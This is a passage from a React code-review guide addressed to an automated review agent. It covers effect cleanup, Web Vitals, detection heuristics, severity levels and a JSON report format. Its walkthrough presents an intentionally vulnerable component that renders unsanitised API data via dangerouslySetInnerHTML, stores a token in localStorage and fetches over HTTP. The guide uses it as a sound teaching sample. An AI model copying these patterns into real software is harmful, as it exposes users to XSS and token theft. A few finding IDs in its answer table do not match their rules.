    const ws = new WebSocket(`wss://prices.example.com/${symbol}`);
    ws.onmessage = (event) => setPrice(JSON.parse(event.data).price);
    // Missing: return () => ws.close();
  }, [symbol]);

  useEffect(() => {
    // 🔴 Interval never cleared — keeps running after unmount
    const id = setInterval(() => {
      fetch(`/api/price/${symbol}`).then(r => r.json()).then(d => setPrice(d.price));
    }, 5000);
    // Missing: return () => clearInterval(id);
  }, [symbol]);
}
```

### ✅ Good Example — Proper Cleanup

```jsx
function LivePrice({ symbol }) {
  const [price, setPrice] = useState(null);

  useEffect(() => {
    const ws = new WebSocket(`wss://prices.example.com/${symbol}`);
    ws.onmessage = (event) => setPrice(JSON.parse(event.data).price);

    return () => ws.close(); // ✅ Cleanup
  }, [symbol]);

  useEffect(() => {
    const controller = new AbortController();

    const id = setInterval(() => {
      fetch(`/api/price/${symbol}`, { signal: controller.signal })
        .then(r => r.json())
        .then(d => setPrice(d.price))
        .catch(err => { if (err.name !== 'AbortError') throw err; });
    }, 5000);

    return () => {
      clearInterval(id);       // ✅ Cleanup interval
      controller.abort();       // ✅ Cancel in-flight request
    };
  }, [symbol]);
}
```

### 🔍 Detection Heuristics

```
GREP for: useEffect(
CHECK: Does the effect body contain any of:
  - addEventListener → MUST have removeEventListener in cleanup
  - setInterval → MUST have clearInterval in cleanup
  - setTimeout → SHOULD have clearTimeout in cleanup
  - new WebSocket → MUST have ws.close() in cleanup
  - new EventSource → MUST have es.close() in cleanup
  - new MutationObserver/IntersectionObserver/ResizeObserver → MUST have .disconnect() in cleanup
  - fetch( → SHOULD have AbortController in cleanup
FLAG if: Effect body subscribes to something but return cleanup function is missing or incomplete.
```

---

## 2.9 Web Vitals

Core Web Vitals are Google's page experience metrics — they directly affect search ranking and user experience.

### ✅ Rules

| # | Rule |
|---|------|
| P9.1 | **LCP (Largest Contentful Paint)**: Keep under 2.5s. Preload hero images, use SSR/SSG for critical content, eliminate render-blocking resources. |
| P9.2 | **INP (Interaction to Next Paint)**: Keep under 200ms. Avoid long tasks on the main thread, use `useTransition` for non-urgent updates, defer heavy computation to Web Workers. |
| P9.3 | **CLS (Cumulative Layout Shift)**: Keep under 0.1. Set explicit dimensions on images/videos/ads, use `font-display: swap`, avoid dynamically injecting content above the fold. |
| P9.4 | Monitor Web Vitals in production using `web-vitals` library or Real User Monitoring (RUM). |
| P9.5 | Run Lighthouse audits regularly and maintain a performance budget. |
| P9.6 | Avoid layout thrashing — batch DOM reads and writes. |

### ❌ Bad Example — Layout Shift from Dynamic Content

```jsx
function Feed() {
  const [banner, setBanner] = useState(null);

  useEffect(() => {
    // 🔴 Banner loads after content, pushes everything down → high CLS
    fetch('/api/banner').then(r => r.json()).then(setBanner);
  }, []);

  return (
    <div>
      {banner && <img src={banner.url} alt="Ad" />} {/* 🔴 No width/height */}
      <h1>News Feed</h1>
      <ArticleList />
    </div>
  );
}
```

### ✅ Good Example — Reserved Space

```jsx
function Feed() {
  const [banner, setBanner] = useState(null);

  useEffect(() => {
    fetch('/api/banner').then(r => r.json()).then(setBanner);
  }, []);

  return (
    <div>
      {/* ✅ Space is always reserved — no layout shift when banner loads */}
      <div style={{ width: '100%', height: 250, background: '#f0f0f0' }}>
        {banner && (
          <img
            src={banner.url}
            alt="Promotional banner"
            width={728}
            height={250}
            loading="eager"
          />
        )}
      </div>
      <h1>News Feed</h1>
      <ArticleList />
    </div>
  );
}
```

### 🔍 Detection Heuristics

```
CHECK for LCP:
  - Are hero images/critical resources preloaded? (<link rel="preload">)
  - Is SSR/SSG used for above-the-fold content?
  FLAG if: Large images/content load client-side without preloading.

CHECK for INP:
  - GREP for: Long synchronous operations in event handlers (sorting 1000+ items, complex calculations)
  FLAG if: Heavy computation runs on click/input handlers without useTransition or Web Worker offloading.

CHECK for CLS:
  - GREP for: <img without width/height attributes
  - GREP for: Dynamically injected content above fold without reserved space
  - GREP for: @font-face without font-display: swap
  FLAG: Items contributing to layout shift.

GREP for: web-vitals, reportWebVitals, getCLS, getLCP, getINP
FLAG if: Missing — suggest adding production Web Vitals monitoring.
```

---

# Part 3 — Agent Instructions

---

## How to Use This Guide

1. **Receive** the target React codebase (file paths or repository).
2. **Scan** each section of this guide in order (Part 1 → Part 2).
3. For each section, apply the **Detection Heuristics** to search through the codebase.
4. For each finding, classify severity and produce a structured report.
5. **Prioritize** findings using the severity matrix below.

---

## Severity Matrix

| Severity | Description | Action Required |
|----------|-------------|-----------------|
| 🔴 **Critical** | Actively exploitable vulnerability or severe performance regression. Data breach, XSS, arbitrary code execution, page crash on load. | Must fix before deployment. |
| 🟠 **High** | Security weakness that could be exploited with some effort, or performance issue causing noticeable user experience degradation (&gt;3s load, visible jank). | Fix in current sprint. |
| 🟡 **Medium** | Defense-in-depth improvement or moderate performance gain. Not immediately exploitable but increases risk. | Plan for next sprint. |
| 🔵 **Low** | Best practice recommendation. Improves code quality and resilience but no immediate impact. | Address when convenient. |

---

## Output Format

For each finding, produce a JSON object following this schema:

```json
{
  "id": "S1.1-001",
  "severity": "Critical",
  "category": "Security > XSS Prevention",
  "rule": "S1.1",
  "file": "src/components/Comment.jsx",
  "line": 14,
  "title": "Unsanitized user input in dangerouslySetInnerHTML",
  "description": "The `userComment` prop is passed directly to `dangerouslySetInnerHTML` without sanitization. An attacker can inject arbitrary HTML/JS, leading to XSS.",
  "code_snippet": "dangerouslySetInnerHTML={{ __html: userComment }}",
  "suggested_fix": "Sanitize the input using DOMPurify: `DOMPurify.sanitize(userComment)` before passing to `dangerouslySetInnerHTML`.",
  "reference": "REACT_CODE_REVIEW_GUIDE.md#11-xss-prevention"
}
```

Wrap all findings in a top-level report:

```json
{
  "report": {
    "generated_at": "2026-02-11T20:00:00Z",
    "repository": "my-react-app",
    "total_findings": 12,
    "by_severity": {
      "critical": 2,
      "high": 3,
      "medium": 5,
      "low": 2
    },
    "findings": [ ... ]
  }
}
```

---

## Example Analysis Walkthrough

**Input**: A file `src/pages/Profile.jsx`:

```jsx
import React, { useState, useEffect } from 'react';

function Profile({ userId }) {
  const [user, setUser] = useState(null);
  const [bio, setBio] = useState('');

  useEffect(() => {
    fetch(`http://api.example.com/users/${userId}`)
      .then(res => res.json())
      .then(data => {
        setUser(data);
        setBio(data.bio);
        localStorage.setItem('token', data.token);
        console.log('User data:', data);
      });
  }, [userId]);

  return (
    <div>
      <h1>{user?.name}</h1>
      <div dangerouslySetInnerHTML={{ __html: bio }} />
      <a href={user?.website}>Portfolio</a>
    </div>
  );
}

export default Profile;
```

**Expected Findings**:

| ID | Severity | Rule | Issue |
|----|----------|------|-------|
| S1.1-001 | 🔴 Critical | S1.1 | `bio` from API passed to `dangerouslySetInnerHTML` without sanitization |
| S1.2-001 | 🟡 Medium | S1.2 | `user.website` passed to `href` without protocol validation |
| S3.1-001 | 🟠 High | S3.1 | Token stored in `localStorage` |
| S4.3-001 | 🟡 Medium | S4.3 | Full user object logged via `console.log` |
| S7.1-001 | 🟠 High | S7.1 | API call uses HTTP instead of HTTPS |
| P6.6-001 | 🟡 Medium | P8.2 | No `AbortController` cleanup in `useEffect` fetch |
| P5.4-001 | 🔵 Low | P5.4 | No explicit `width`/`height` if user avatar is rendered as `<img>` |

---

## Final Notes for the Agent

1. **Be thorough** — scan every file in `src/`. Don't stop at the first finding.
2. **Avoid false positives** — if a pattern matches but is clearly safe in context (e.g., `dangerouslySetInnerHTML` with a sanitization call on the previous line), skip it or mark as informational.
3. **Group related findings** — if the same pattern appears in 10 files, create one finding with `affected_files: [...]` instead of 10 separate findings.
4. **Provide actionable fixes** — every finding MUST include a `suggested_fix` with specific code the developer can apply.
5. **Check both security AND performance** — a comprehensive review covers both. Never skip Part 2.
6. **Respect scope** — do not flag test files (`*.test.jsx`, `*.spec.js`) for security issues like `console.log` or hardcoded strings, unless they contain credentials that would be committed.
